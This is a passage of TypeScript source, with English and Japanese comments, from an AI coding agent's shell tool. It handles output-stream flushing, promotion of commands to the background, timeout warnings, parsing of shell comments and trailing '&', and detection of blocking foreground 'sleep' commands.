  const lines = numstatOutput.split('\n').filter(Boolean);

  const normalizeFilePath = (filePath: string): string => {
    let p = filePath.trim();
    // Brace rename: `{old => new}` or `dir/{old => new}/file`
    // 波括弧形式のリネーム: `{old => new}` や `dir/{old => new}/file`
    p = p.replace(/\{[^}]*?=>\s*([^}]*)\}/g, '$1');
    // Bare rename across directories: `old/path/file => new/path/file`
    // ディレクトリをまたぐ素のリネーム: `old/path/file => new/path/file`
    if (p.includes('=>')) {
      const m = p.match(/^(.*?)\s=>\s(.*)$/);
      if (m) p = m[2]!.trim();
    }
    return p;
  };

  for (const line of lines) {
    // Format: "<additions>\t<deletions>\t<path>" — a literal "-" stands
    // in for both counts on binary entries.
    // 形式: "<追加>\t<削除>\t<パス>"。バイナリのエントリでは両方の数の代わりにリテラルの "-" が入る。
    const m = line.match(/^([\d-]+)\t([\d-]+)\t(.+)$/);
    if (!m) continue;
    const filePath = normalizeFilePath(m[3]!);
    if (m[1] === '-' && m[2] === '-') {
      // Binary file: numstat omits exact counts. Fall back to a fixed
      // estimate so the entry isn't missing entirely (which would zero
      // out attribution for the file).
      // バイナリファイル: numstat は正確な数を省く。エントリが丸ごと欠けると（そのファイルの帰属が
      // ゼロになってしまうので）、固定の見積もり値にフォールバックする。
      sizes.set(filePath, BINARY_DIFF_SIZE_FALLBACK);
      continue;
    }
    const adds = parseInt(m[1]!, 10);
    const dels = parseInt(m[2]!, 10);
    if (Number.isNaN(adds) || Number.isNaN(dels)) continue;
    sizes.set(filePath, (adds + dels) * APPROX_CHARS_PER_LINE);
  }

  return sizes;
}

// 【補足】実行中出力を UI へ反映する間隔（1 秒）、出力が無いときのハートビート間隔（10 秒）、
// フォアグラウンド実行の既定タイムアウト（120 秒）。タイムアウトに達するとバックグラウンドへの昇格などが関係する。
export const OUTPUT_UPDATE_INTERVAL_MS = 1000;
export const DEFAULT_SHELL_HEARTBEAT_INTERVAL_MS = 10_000;
const DEFAULT_FOREGROUND_TIMEOUT_MS = 120000;

/**
 * Time we give SIGTERM to settle a promoted-then-cancelled child
 * before escalating to SIGKILL. Mirrors `SIGKILL_TIMEOUT_MS` inside
 * `ShellExecutionService` (which runs the same SIGTERM-then-SIGKILL
 * pattern on the non-promote cancel path) but kept as a separate
 * constant here so tuning one doesn't silently change the other.
 *
 * 日本語
 * 昇格（promote）後にキャンセルされた子プロセスに対し、SIGKILL へエスカレートする前に SIGTERM で
 * 終了を待つ時間。`ShellExecutionService` 内の `SIGKILL_TIMEOUT_MS`（昇格しないキャンセル経路で同じ
 * SIGTERM→SIGKILL パターンを実行する）と同じ趣旨だが、片方の調整が黙ってもう片方を変えないよう
 * ここでは別の定数にしている。
 */
const PROMOTE_CANCEL_SIGKILL_TIMEOUT_MS = 200;

/**
 * Maximum wait for the output stream flush before transitioning the
 * registry. Shared by the promote settle path and `executeBackground`'s
 * settle path — see `endStreamThenSettle`.
 *
 * 日本語
 * レジストリの状態を遷移させる前に、出力ストリームのフラッシュを待つ最大時間。昇格の確定処理と
 * `executeBackground` の確定処理で共有する — `endStreamThenSettle` を参照。
 */
const OUTPUT_FLUSH_TIMEOUT_MS = 10_000;

/**
 * End `stream` and run `settle` exactly once after its queued writes
 * have been flushed to the underlying fd (`'finish'`). `stream.end()`
 * is asynchronous — pending writes can still be in the libuv queue
 * when it returns, so transitioning the registry before the flush
 * lets `/tasks` consumers (and the status sidecar) observe a terminal
 * status and read the output file BEFORE the trailing bytes are on
 * disk, producing truncated logs. `'error'` covers a late EIO /
 * ENOSPC racing `.end()` itself, an already-destroyed or
 * already-finished stream short-circuits (neither event would ever
 * fire on it), and the timer backstops a stream wedged mid-flush —
 * whichever lands first, `settle` runs exactly once.
 *
 * 日本語
 * `stream` を終了させ、キューに積まれた書き込みが下層のファイルディスクリプタへフラッシュされた後
 * （`'finish'`）に `settle` をちょうど 1 回だけ実行する。`stream.end()` は非同期で、戻った時点でも保留中の
 * 書き込みが libuv のキューに残っていることがある。フラッシュ前にレジストリを遷移させると、`/tasks` の
 * 利用側（とステータスのサイドカーファイル）が終了状態を観測し、末尾のバイトがディスクに書かれる「前に」
 * 出力ファイルを読んでしまい、ログが途切れる。`'error'` は `.end()` 自体と競合する遅れた EIO / ENOSPC を
 * カバーし、すでに破棄済み・終了済みのストリームは即座に処理する（どちらのイベントも発火しないため）。
 * タイマーはフラッシュ途中で詰まったストリームの保険である — どれが先に来ても `settle` はちょうど 1 回だけ実行される。
 * 【補足】settled フラグで多重実行を防ぐ「一度だけ実行（run once）」パターン。timer.unref() で、このタイマーが
 * Node.js プロセスの終了を妨げないようにしている。
 */
function endStreamThenSettle(
  stream: fs.WriteStream,
  origin: 'promote' | 'background',
  shellId: string,
  settle: () => void,
): void {
  let settled = false;
  let flushTimer: ReturnType<typeof setTimeout> | null = null;
  const runOnce = () => {
    if (settled) return;
    settled = true;
    if (flushTimer !== null) clearTimeout(flushTimer);
    settle();
  };
  // A destroyed or already-finished stream emits neither 'finish' nor
  // 'error' — `.end()` on it is a silent no-op (Node only delivers
  // ERR_STREAM_DESTROYED to an `end()` callback), so waiting would
  // always burn the full timeout with nothing left to flush.
  // `writableFinished`, not `writableEnded`: the latter is already
  // true mid-flush, which is exactly the window this helper waits for.
  //
  // 日本語
  // 破棄済みまたは終了済みのストリームは 'finish' も 'error' も発火しない — それに対する `.end()` は黙って
  // 何もしない（Node は ERR_STREAM_DESTROYED を `end()` のコールバックにしか渡さない）ので、待つと
  // フラッシュするものが無いのに毎回タイムアウトいっぱいまで待ってしまう。
  // `writableEnded` ではなく `writableFinished` を見る。前者はフラッシュ途中ですでに true になり、
  // それこそがこのヘルパーが待つべき区間だから。
  if (stream.destroyed || stream.writableFinished) {
    runOnce();
    return;
  }
  try {
    flushTimer = setTimeout(() => {
      debugLogger.warn(
        `${origin}: output stream flush timed out for ${shellId} after ${OUTPUT_FLUSH_TIMEOUT_MS}ms — transitioning registry without flush confirmation`,
      );
      runOnce();
    }, OUTPUT_FLUSH_TIMEOUT_MS);
    flushTimer.unref();
    stream.once('finish', runOnce);
    stream.once('error', runOnce);
    stream.end();
  } catch (closeErr) {
    debugLogger.warn(
      `${origin}: closing output stream on settle threw: ${getErrorMessage(closeErr)}`,
    );
    runOnce();
  }
}

/**
 * PR-2.5 slots shared between the foreground `execute()` postPromote
 * handlers and the post-resolve `handlePromotedForeground` finalizer.
 * The handlers fire on the service side as soon as promote happens;
 * the finalizer runs after `await resultPromise` returns. They race —
 * the buffer + settle-queue absorb the race so neither chunks nor the
 * eventual exit info are lost. See `executeForeground` for the wiring
 * and `handlePromotedForeground` for the drain logic.
 *
 * 日本語
 * フォアグラウンドの `execute()` が登録する postPromote ハンドラと、結果確定後の
 * `handlePromotedForeground` 仕上げ処理の間で共有する PR-2.5 の格納領域。ハンドラは昇格（promote）が
 * 起きた瞬間にサービス側で発火し、仕上げ処理は `await resultPromise` が戻った後に動く。両者は競合するが、
 * バッファと settle キューがその競合を吸収するので、出力チャンクも最終的な終了情報も失われない。
 * 配線は `executeForeground`、取り出し（drain）ロジックは `handlePromotedForeground` を参照。
 * 【補足】「昇格」とは、フォアグラウンド実行中のコマンドを（Ctrl+B やタイムアウトで）バックグラウンド
 * タスクへ切り替えること。
 */
interface PromoteArtifacts {
  /**
   * Chunks observed by `postPromote.onData` BEFORE the stream is
   * open. Drained into the stream once `handlePromotedForeground`
   * opens it. After drain this stays empty for the rest of the run.
   *
   * 日本語
   * ストリームが開かれる「前」に `postPromote.onData` が受け取ったチャンク。`handlePromotedForeground` が
   * ストリームを開いた時点でそこへ流し込まれ、以後は実行終了まで空のまま。
   */
  buffer: string[];
  /**
   * Append-mode write stream to `bg_xxx.output`. Null until
   * `handlePromotedForeground` opens it. Closed by `onSettleWired`.
   *
   * 日本語
   * `bg_xxx.output` への追記モードの書き込みストリーム。`handlePromotedForeground` が開くまでは null。
   * `onSettleWired` が閉じる。
   */
  stream: fs.WriteStream | null;
  /**
   * Latched true when the output stream is no longer accepting writes.
   * Two paths set it:
   *
   * 1. Stream open failed (`fs.createWriteStream` threw OR fired an
   *    async `'error'` event before bytes could land). The stream
   *    will never reopen; future `onData` chunks must drop.
   * 2. Settle has fired and `onSettleWired` has drained the buffer
   *    and called `stream.end()`. The stream is closing; any chunk
   *    that arrives during the `.end()` flush window (rare but
   *    possible on PTY when kernel buffers deliver late) MUST drop
   *    rather than be pushed into the buffer — at this point the
   *    buffer has no remaining drain path (the foreground finalizer
   *    has returned).
   *
   * Without this flag the buffer would grow without bound under a
   * sustained child whose output file we can't open, OR strand
   * late-arriving post-settle bytes in an undrainable buffer.
   *
   * 日本語
   * 出力ストリームがもう書き込みを受け付けないときに true に固定（ラッチ）される。立つ経路は 2 つ:
   *
   * 1. ストリームのオープンに失敗した（`fs.createWriteStream` が例外を投げた、またはバイトが書かれる前に
   *    非同期の `'error'` イベントが発火した）。ストリームは二度と開かないので、以後の `onData` チャンクは捨てる。
   * 2. settle が発火し、`onSettleWired` がバッファを流し込んで `stream.end()` を呼んだ。ストリームは閉じつつあり、
   *    `.end()` のフラッシュ区間中に届いたチャンク（まれだが、PTY でカーネルバッファが遅れて届くとありうる）は
   *    バッファに積まずに捨てなければならない — この時点でバッファにはもう取り出し経路が無い
   *    （フォアグラウンドの仕上げ処理はすでに戻っている）。
   *
   * このフラグが無いと、出力ファイルを開けないまま出力し続ける子プロセスでバッファが際限なく増えるか、
   * settle 後に遅れて届いたバイトが取り出せないバッファに取り残される。
   */
  streamClosed: boolean;
  /**
   * Settle handler installed by `handlePromotedForeground` once the
   * registry entry exists. Null until then; `onSettle` calls below
   * queue into `settleQueued` if this isn't yet set.
   *
   * 日本語
   * レジストリのエントリができた時点で `handlePromotedForeground` が設置する settle ハンドラ。それまでは null で、
   * 未設定の間に来た `onSettle` 呼び出しは `settleQueued` に積まれる。
   */
  onSettleWired: ((info: ShellPostPromoteSettleInfo) => void) | null;
  /**
   * Settle info captured by `postPromote.onSettle` before the wired
   * handler was installed. `handlePromotedForeground` checks this and
   * fires the wired handler synchronously after registering.
   *
   * 日本語
   * 配線済みハンドラが設置される前に `postPromote.onSettle` が受け取った settle 情報。
   * `handlePromotedForeground` はこれを確認し、登録後に配線済みハンドラを同期的に発火させる。
   */
  settleQueued: ShellPostPromoteSettleInfo | null;
}

// Long-run advisory threshold: half the EFFECTIVE foreground timeout
// (not the default), computed per-invocation by `longRunThresholdFor`.
// Couples to whichever timeout actually governs THIS command — so a
// user who sets `timeout: 600_000` (10 min) gets the advisory at 5 min,
// not at 60s. The 1/2 ratio is chosen so the hint surfaces well before
// the timeout would hard-kill, but late enough that normal foreground
// commands (under the 120s default) don't trigger it before ~60s.
//
// Floor of 1000ms guards the pathological tiny-positive-timeout edge.
// `timeout <= 0` is already rejected by `validateToolParamValues` so
// only positive values reach here, but `timeout: 1` (or any value < 2)
// would otherwise produce `Math.floor(timeout / 2) = 0` and make
// `elapsedMs >= 0` fire on every invocation showing "ran for 0s",
// surfacing the hint before the command had a chance to fail by
// timing out.
//
// 日本語
// 長時間実行の助言を出すしきい値: （既定値ではなく）「実効」フォアグラウンドタイムアウトの半分で、
// 呼び出しごとに `longRunThresholdFor` が計算する。このコマンドを実際に支配するタイムアウトに連動するので、
// `timeout: 600_000`（10 分）を指定したユーザーには 60 秒ではなく 5 分で助言が出る。1/2 という比率は、
// タイムアウトで強制終了されるより十分前に助言を出しつつ、通常のフォアグラウンドコマンド（既定 120 秒未満）
// では約 60 秒より前には出ないように選んでいる。
//
// 下限 1000ms は、極端に小さい正のタイムアウトという異常ケースへのガード。`timeout <= 0` は
// `validateToolParamValues` ですでに拒否されるので正の値しか来ないが、`timeout: 1`（または 2 未満の値）だと
// `Math.floor(timeout / 2) = 0` となり、`elapsedMs >= 0` が毎回成立して「0 秒実行した」という助言を、
// コマンドがタイムアウトで失敗する前に出してしまう。
const MIN_LONG_RUN_THRESHOLD_MS = 1000;
function longRunThresholdFor(effectiveTimeoutMs: number): number {
  return Math.max(
    MIN_LONG_RUN_THRESHOLD_MS,
    Math.floor(effectiveTimeoutMs / 2),
  );
}

// 【補足】タイムアウトの 15 秒前に「まもなくタイムアウトする（Ctrl+B でバックグラウンド継続可）」という警告を
// ライブ出力へ追記する。foregroundTimeoutWarningDelayFor は警告を出すまでの遅延（ms）を計算し、
// タイムアウトが 15 秒以下、または残り時間が無ければ null（警告しない）を返す。
// appendForegroundTimeoutWarning は出力が文字列なら末尾に連結、AnsiOutput（行×トークンの配列）なら
// 赤字・太字の行を 1 行追加する。
const FOREGROUND_TIMEOUT_WARNING_LEAD_MS = 15_000;
const FOREGROUND_TIMEOUT_WARNING =
  'Warning: this command is about to time out. In the interactive TUI, press Ctrl+B to keep it running in the background.';

function foregroundTimeoutWarningDelayFor(
  effectiveTimeoutMs: number,
  elapsedMs: number,
): number | null {
  if (effectiveTimeoutMs <= FOREGROUND_TIMEOUT_WARNING_LEAD_MS) {
    return null;
  }
  const remainingMs = effectiveTimeoutMs - elapsedMs;
  if (remainingMs <= 0) {
    return null;
  }
  return Math.max(0, remainingMs - FOREGROUND_TIMEOUT_WARNING_LEAD_MS);
}

function appendForegroundTimeoutWarning(
  output: string | AnsiOutput,
): string | AnsiOutput {
  if (typeof output === 'string') {
    return output
      ? `${output}\n\n${FOREGROUND_TIMEOUT_WARNING}`
      : FOREGROUND_TIMEOUT_WARNING;
  }

  return [
    ...output,
    [
      {
        text: FOREGROUND_TIMEOUT_WARNING,
        bold: true,
        italic: false,
        underline: false,
        dim: false,
        inverse: false,
        fg: '#ff5555',
        bg: '',
      },
    ],
  ];
}

/**
 * Format the long-run advisory appended to long foreground commands.
 * Exported so tests and any future consumer (e.g. an alternative
 * renderer) can render the same text without duplicating the threshold
 * logic.
 *
 * Wording deliberately keeps the dialog mention conditional ("when
 * running interactively") so the LLM doesn't relay misleading guidance
 * to non-TTY users (`-p` headless / ACP / SDK consumers, where no
 * dialog or footer pill exists). `/tasks` and the on-disk output file
 * work in every mode.
 *
 * 日本語
 * 長時間かかったフォアグラウンドコマンドの結果に追記する助言文を組み立てる。テストや将来の利用側
 * （例: 別のレンダラー）が、しきい値ロジックを重複させずに同じ文面を出せるよう export している。
 *
 * 文面ではダイアログへの言及を意図的に条件付き（"when running interactively"）にしており、TTY でない
 * ユーザー（`-p` のヘッドレス / ACP / SDK 利用側。ダイアログもフッターの表示も無い）に LLM が誤解を招く
 * 案内を伝えないようにしている。`/tasks` とディスク上の出力ファイルはどのモードでも使える。
 * 【補足】「直前のコマンドを再実行するな」と明記するのは、deploy や git push などの二重実行を防ぐため。
 */
export function buildLongRunningForegroundHint(elapsedMs: number): string {
  const seconds = Math.round(elapsedMs / 1000);
  return (
    `Note: this foreground command ran for ${seconds}s. ` +
    `Next time you run a similar long-running process (build watchers, ` +
    `dev servers, soak tests, polling loops), pass \`is_background: true\` ` +
    `so the agent isn't blocked while the command runs. ` +
    `(This is forward-looking guidance for FUTURE invocations — do NOT ` +
    `re-run the command that just completed; for stateful operations ` +
    `like deploys, migrations, or git push, that would cause double ` +
    `side effects.) The output of background runs stays inspectable ` +
    `via /tasks (text, any mode) or the on-disk output file; in ` +
    `interactive mode the Background tasks dialog also has a per-entry ` +
    `detail view + live updates.`
  );
}

/**
 * Detect standalone or leading `sleep N` patterns that should use Monitor
 * instead. Catches `sleep 5`, `sleep 2.5`, `sleep 2s`,
 * `sleep 5 && check`, `sleep 5; check`, `sleep 5 # wait` -- but not sleep
 * inside pipelines, subshells, backgrounded commands, or scripts (those are
 * fine).
 *
 * 日本語
 * Monitor を使うべき、単独または先頭の `sleep N` パターンを検出する。`sleep 5`、`sleep 2.5`、`sleep 2s`、
 * `sleep 5 && check`、`sleep 5; check`、`sleep 5 # wait` を捕まえるが、パイプライン・サブシェル・
 * バックグラウンド化されたコマンド・スクリプト内の sleep は対象外（それらは問題ない）。
 * 【補足】エージェントが「sleep して待つ」ことでフォアグラウンドを無駄にブロックするのを防ぐためのガード。
 * 検出時は文字列（説明）、非検出なら null を返す。
 */
export function detectBlockedSleepPattern(command: string): string | null {
  return detectBlockedSleepPatternDetails(command)?.description ?? null;
}

type BlockedSleepPatternDetails = {
  description: string;
  isStandalone: boolean;
  intentionalSleepRejection?: string;
};

function detectBlockedSleepPatternDetails(
  command: string,
): BlockedSleepPatternDetails | null {
  // Strip trailing shell comments first; otherwise `sleep 5 # wait` would
  // present `# wait` as the suffix, which `getSleepSequentialSeparator`
  // rejects (only &&/||/;/\n are recognized), letting the foreground sleep
  // bypass the guard. Shell ignores top-level trailing comments, so for the
  // purposes of detection they are equivalent to end-of-command.
  //
  // 日本語
  // まず末尾のシェルコメントを取り除く。そうしないと `sleep 5 # wait` で `# wait` が後続部分として扱われ、
  // `getSleepSequentialSeparator` がそれを拒否し（&&/||/;/\n しか認識しない）、フォアグラウンドの sleep が
  // ガードをすり抜けてしまう。シェルはトップレベル末尾のコメントを無視するので、検出の上では
  // コマンドの終端と同じとみなせる。
  // 【補足】以降の手順: (1) `sleep` + 空白で始まるか確認 (2) 時間トークンを切り出して秒に変換し 2 秒未満なら対象外
  // (3) 後続が無い（単独）か &&/||/;/改行 で続くかを判定 (4) 単独 sleep に `# intentional-sleep: 理由` が
  // 付いていれば、理由が十分な長さかつ 10 分以下なら許可（null）、そうでなければ拒否理由を付けて返す。
  const { command: uncommentedCommand, comment } =
    splitTrailingShellComment(command);
  const trimmed = uncommentedCommand.trim();
  if (!trimmed.startsWith('sleep')) return null;
  const afterSleep = trimmed.slice('sleep'.length);
  if (!afterSleep || !/\s/.test(afterSleep[0]!)) return null;

  let index = 0;
  while (index < afterSleep.length && /\s/.test(afterSleep[index]!)) {
    index++;
  }
  const durationStart = index;
  while (
    index < afterSleep.length &&
    !/\s/.test(afterSleep[index]!) &&
    ![';', '&', '|', '\n'].includes(afterSleep[index]!)
  ) {
    index++;
  }

  const durationToken = afterSleep.slice(durationStart, index);
  const secs = parseSleepDurationToSeconds(durationToken);
  if (secs === null || secs < 2) return null;

  const suffix = afterSleep.slice(index);
  const separator = getSleepSequentialSeparator(suffix);
  if (separator === null) return null;

  const rest = separator.rest.trim();
  const isStandalone = !rest;
  const description = rest
    ? `sleep ${durationToken} followed by: ${rest}`
    : `standalone sleep ${durationToken}`;
  const trimmedComment = comment?.trim();
  if (
    isStandalone &&
    trimmedComment?.startsWith(INTENTIONAL_SLEEP_COMMENT_PREFIX)
  ) {
    const reason = getIntentionalSleepReason(trimmedComment);
    if (reason === null) {
      return {
        description,
        isStandalone,
        intentionalSleepRejection:
          'The intentional-sleep comment was recognized, but the reason is too short; explain why the delay is needed after `intentional-sleep:`.',
      };
    }
    if (secs > MAX_INTENTIONAL_SLEEP_SECONDS) {
      return {
        description,
        isStandalone,
        intentionalSleepRejection:
          'The intentional-sleep comment was recognized, but foreground sleeps over 10 minutes are not allowed; use is_background: true or Monitor for longer waits.',
      };
    }
    debugLogger.debug('intentional sleep allowed', {
      durationSeconds: secs,
      reason,
    });
    return null;
  }
  return { description, isStandalone };
}

const INTENTIONAL_SLEEP_COMMENT_PREFIX = 'intentional-sleep:';
const MAX_INTENTIONAL_SLEEP_SECONDS = 10 * 60;
// Require a real reason, not a trivial opt-out like "wait".
// "wait" のような形だけの回避ではなく、本当の理由を要求する（8 文字以上）。
const MIN_INTENTIONAL_SLEEP_REASON_LENGTH = 8;

function getIntentionalSleepReason(trimmedComment: string): string | null {
  const reason = trimmedComment
    .slice(INTENTIONAL_SLEEP_COMMENT_PREFIX.length)
    .trim();
  return reason.length >= MIN_INTENTIONAL_SLEEP_REASON_LENGTH ? reason : null;
}

// 【補足】sleep の時間トークン（例: "5"、"2.5"、"2s"、"100ms"、"1m"）を秒数に変換する。
// 数値部分を手書きの走査で切り出し（正規表現を避けている）、単位 ms/s/m/h/d に応じて換算。未知の単位は null。
function parseSleepDurationToSeconds(token: string): number | null {
  if (!token) return null;

  let index = 0;
  let seenDigit = false;
  let seenDot = false;
  while (index < token.length) {
    const char = token[index]!;
    if (char >= '0' && char <= '9') {
      seenDigit = true;
      index++;
      continue;
    }
    if (char === '.' && !seenDot) {
      seenDot = true;
      index++;
      continue;
    }
    break;
  }

  if (!seenDigit) return null;
  const value = Number.parseFloat(token.slice(0, index));
  if (!Number.isFinite(value)) return null;

  const unit = token.slice(index).toLowerCase();
  switch (unit || 's') {
    case 'ms':
      return value / 1000;
    case 's':
      return value;
    case 'm':
      return value * 60;
    case 'h':
      return value * 60 * 60;
    case 'd':
      return value * 60 * 60 * 24;
    default:
      return null;
  }
}

// 【補足】sleep の後ろが「何も無い」か「逐次実行の区切り（&&、||、;、改行）」で続くかを判定する。
// 該当すれば区切り以降の残り（rest）を返し、パイプ `|` や `&`（バックグラウンド）などなら null（ブロック対象外）。
function getSleepSequentialSeparator(suffix: string): { rest: string } | null {
  let index = 0;
  while (
    index < suffix.length &&
    suffix[index] !== '\n' &&
    /\s/.test(suffix[index]!)
  ) {
    index++;
  }

  const restWithSeparator = suffix.slice(index);
  if (!restWithSeparator) return { rest: '' };
  if (
    restWithSeparator.startsWith('&&') ||
    restWithSeparator.startsWith('||')
  ) {
    return { rest: restWithSeparator.slice(2) };
  }
  if (restWithSeparator[0] === ';' || restWithSeparator[0] === '\n') {
    return { rest: restWithSeparator.slice(1) };
  }
  return null;
}

// 【補足】コマンドからトップレベルの最初のシェルコメント（`#` 以降）を切り出し、{ コメント除去後のコマンド, コメント本文 } を返す。
// シングル/ダブルクォート、バッククォート、エスケープ、`$(...)` のネスト深さを追跡する簡易的な字句解析で、
// クォート内やコマンド置換内の `#` はコメントとみなさない。keepCommandsAfterCommentNewline が true なら、
// コメント行の後ろの改行以降のコマンドも残す（false ならコメント位置で打ち切る）。
function splitTrailingShellComment(
  command: string,
  keepCommandsAfterCommentNewline = true,
): {
  command: string;
  comment: string | null;
} {
  let inSingleQuote = false;
  let inDoubleQuote = false;
  let inBacktick = false;
  let escapeNext = false;
  let commandSubstitutionDepth = 0;

  for (let i = 0; i < command.length; i++) {
    const ch = command[i]!;

    if (inSingleQuote) {
      if (ch === "'") inSingleQuote = false;
      continue;
    }

    if (inBacktick) {
      if (escapeNext) {
        escapeNext = false;
        continue;
      }
      if (ch === '\\') {
        escapeNext = true;
        continue;
      }
      if (ch === '`') inBacktick = false;
      continue;
    }

    if (inDoubleQuote) {
      if (escapeNext) {
        escapeNext = false;
        continue;
      }
      if (ch === '\\') {
        escapeNext = true;
        continue;
      }
      if (ch === '"') {
        inDoubleQuote = false;
        continue;
      }
      if (ch === '$' && command[i + 1] === '(') {
        commandSubstitutionDepth++;
        i++;
        continue;
      }
      if (ch === ')' && commandSubstitutionDepth > 0) {
        commandSubstitutionDepth--;
      }
      continue;
    }

    if (escapeNext) {
      escapeNext = false;
      continue;
    }
    if (ch === '\\') {
      escapeNext = true;
      continue;
    }
    if (ch === "'") {
      inSingleQuote = true;
      continue;
    }
    if (ch === '"') {
      inDoubleQuote = true;
      continue;
    }
    if (ch === '`') {
      inBacktick = true;
      continue;
    }
    if (ch === '$' && command[i + 1] === '(') {
      commandSubstitutionDepth++;
      i++;
      continue;
    }
    if (ch === ')' && commandSubstitutionDepth > 0) {
      commandSubstitutionDepth--;
      continue;
    }
    if (
      ch === '#' &&
      commandSubstitutionDepth === 0 &&
      (i === 0 || /\s/.test(command[i - 1]!))
    ) {
      const newlineIndex = command.indexOf('\n', i + 1);
      return {
        command:
          newlineIndex === -1 || !keepCommandsAfterCommentNewline
            ? command.slice(0, i)
            : command.slice(0, i) + command.slice(newlineIndex),
        comment:
          newlineIndex === -1
            ? command.slice(i + 1)
            : command.slice(i + 1, newlineIndex),
      };
    }
  }

  return { command, comment: null };
}

function trimTrailingShellComment(command: string): string {
  return splitTrailingShellComment(command, false).command;
}

// 【補足】コマンド末尾に「トップレベルの」バックグラウンド演算子 `&` があるか判定する。
// `&&`、`|&`、`\&`（エスケープ）や、クォート内・コマンド置換内の `&` は false。末尾コメントは先に除去する。
// モデルが is_background を使わずに `cmd &` と書いたケースを検出する用途。
function hasTopLevelTrailingBackgroundOperator(command: string): boolean {
  const commentTrimmed = trimTrailingShellComment(command);
  const trimmed = commentTrimmed.trimEnd();
  if (!trimmed.endsWith('&')) return false;

  const trailingAmpIndex = trimmed.length - 1;
  const previousNonWhitespaceIndex = (() => {
    for (let i = trailingAmpIndex - 1; i >= 0; i--) {
      if (!/\s/.test(trimmed[i]!)) return i;
    }
    return -1;
  })();

  if (previousNonWhitespaceIndex >= 0) {
    const previous = trimmed[previousNonWhitespaceIndex]!;
    if (previous === '&' || previous === '|' || previous === '\\') {
      return false;
    }
  }

  let backslashCount = 0;
  for (let i = trailingAmpIndex - 1; i >= 0 && trimmed[i] === '\\'; i--) {
    backslashCount++;
  }
  if (backslashCount % 2 === 1) return false;

  let inSingleQuote = false;
  let inDoubleQuote = false;
  let inBacktick = false;
  let escapeNext = false;
  let commandSubstitutionDepth = 0;

  for (let i = 0; i <= trailingAmpIndex; i++) {
    const ch = trimmed[i]!;

    if (inSingleQuote) {
      if (ch === "'") inSingleQuote = false;
      continue;
    }

    if (inBacktick) {
      if (escapeNext) {
        escapeNext = false;
        continue;
      }
      if (ch === '\\') {
        escapeNext = true;
        continue;
      }
      if (ch === '`') inBacktick = false;
      continue;
    }

    if (inDoubleQuote) {
      if (escapeNext) {
        escapeNext = false;
        continue;
      }
      if (ch === '\\') {
        escapeNext = true;
        continue;
      }
      if (ch === '"') {
        inDoubleQuote = false;
        continue;
      }
      if (ch === '$' && trimmed[i + 1] === '(') {
        commandSubstitutionDepth++;
        i++;
        continue;
      }
      if (ch === ')' && commandSubstitutionDepth > 0) {
        commandSubstitutionDepth--;
      }
      continue;
    }

    if (escapeNext) {
      escapeNext = false;
      continue;
    }
    if (ch === '\\') {
      escapeNext = true;
      continue;
    }
    if (ch === "'") {
      inSingleQuote = true;
      continue;
    }
    if (ch === '"') {
      inDoubleQuote = true;
      continue;
    }
    if (ch === '`') {
      inBacktick = true;
      continue;
    }
    if (ch === '$' && trimmed[i + 1] === '(') {
      commandSubstitutionDepth++;
      i++;
      continue;
    }
    if (ch === ')' && commandSubstitutionDepth > 0) {
      commandSubstitutionDepth--;
      continue;
    }
    if (i === trailingAmpIndex) {
      return commandSubstitutionDepth === 0;
    }
  }

  return false;
}

// 【補足】LLM がツール呼び出しで渡すパラメータ（JSON スキーマは末尾の ShellTool で定義）。
// command: 実行するコマンド / is_background: バックグラウンド実行するか / timeout: フォアグラウンドのタイムアウト（ms）
// description: 何をするコマンドかの説明（確認ダイアログ等に表示）/ directory: 実行ディレクトリ（省略時はワークスペース）
// `?` 付きはオプショナルプロパティ（undefined 可）。
export interface ShellToolParams {
  command: string;
  is_background: boolean;
  timeout?: number;
  description?: string;
  directory?: string;
}

// 【補足】`sed -i 's/…/…/' file` 形式のコマンドを、シェルで実行する代わりに内部でシミュレートして
// ファイル編集ツールと同じ差分プレビュー・確認・書き込みを行うための準備データ。
// 元内容（originalContent）と置換後の内容（newContent）、改行コード等のメタ情報を保持する。
interface PreparedSedEdit {
  filePath: string;
  fileName: string;
  originalContent: string;
  newContent: string;
  meta: ReadTextFileResponse['_meta'];
}

// 【補足】sed 置換のシミュレーション失敗（不正な正規表現など）と、ユーザー/タイムアウトによる中断を
// 区別するための専用エラークラス。executeSedEdit の catch で instanceof により分岐する。
class SedEditSimulationError extends Error {
  constructor(message: string) {
    super(message);
    this.name = 'SedEditSimulationError';
  }
}

class SedEditCancelledError extends Error {
  constructor() {
    super('Command was cancelled by user before it could complete.');
    this.name = 'SedEditCancelledError';
  }
}

// 【補足】中断シグナル（AbortSignal）の reason から name を取り出す（例: タイムアウトなら 'TimeoutError'）。
// reason は unknown 型なので、typeof / `in` 演算子による型ガードで安全に絞り込んでからアクセスしている。
function getAbortReasonName(signal: AbortSignal): string | undefined {
  const reason = signal.reason as unknown;
  if (
    typeof reason === 'object' &&
    reason !== null &&
    'name' in reason &&
    typeof reason.name === 'string'
  ) {
    return reason.name;
  }
  return undefined;
}

// 【補足】コマンド先頭の環境変数代入（`FOO=bar cmd`）を検出する正規表現。sed 編集の内部シミュレーション対象から外すのに使う。
const LEADING_ENV_ASSIGNMENT_RE = /^\s*[A-Za-z_][A-Za-z0-9_]*=/;

// 【補足】run_shell_command の 1 回分の呼び出しを表すクラス（ShellTool.createInvocation() から生成）。
// BaseToolInvocation<パラメータ型, 結果型> を継承するジェネリクス（Java の総称型と同様）。
// 主な責務:
// 1. getDescription / getDefaultPermission / getConfirmationDetails: 表示文・権限判定・確認ダイアログ情報の生成
// 2. execute: sed 編集の内部処理、フォアグラウンド/バックグラウンド実行、出力の切り詰めと整形
// 3. git commit / gh pr create への帰属情報付与とセッションへのコミット/PR 登録
// sed 関連の private フィールドは、確認ダイアログで提示した編集内容（ユーザーが修正した場合はその内容）を
// 実行時まで保持するためのもの。
export class ShellToolInvocation extends BaseToolInvocation<
  ShellToolParams,
  ToolResult
> {
  private preparedSedEdit: PreparedSedEdit | undefined;
  private confirmedSedNewContent: string | undefined;
  private sedEditPreviewFailed = false;

  constructor(
    private readonly config: Config,
    params: ShellToolParams,
  ) {
    super(params);
  }

  // 【補足】このコマンドが内部シミュレーション可能な `sed -i` 編集なら、その解析結果を返す。
  // サンドボックス実行時・バックグラウンド実行時・先頭に環境変数代入がある場合は対象外（null）で、通常のシェル実行になる。
  // `bash -c '...'` のようなラッパーは stripShellWrapper で外してから解析する。
  private getSedEditInfo(): SedEditInfo | null {
    if (
      this.config.getShellExecutionSandbox?.() ||
      this.params.is_background ||
      LEADING_ENV_ASSIGNMENT_RE.test(this.params.command)
    ) {
      return null;
    }
    const strippedCommand = stripShellWrapper(this.params.command);
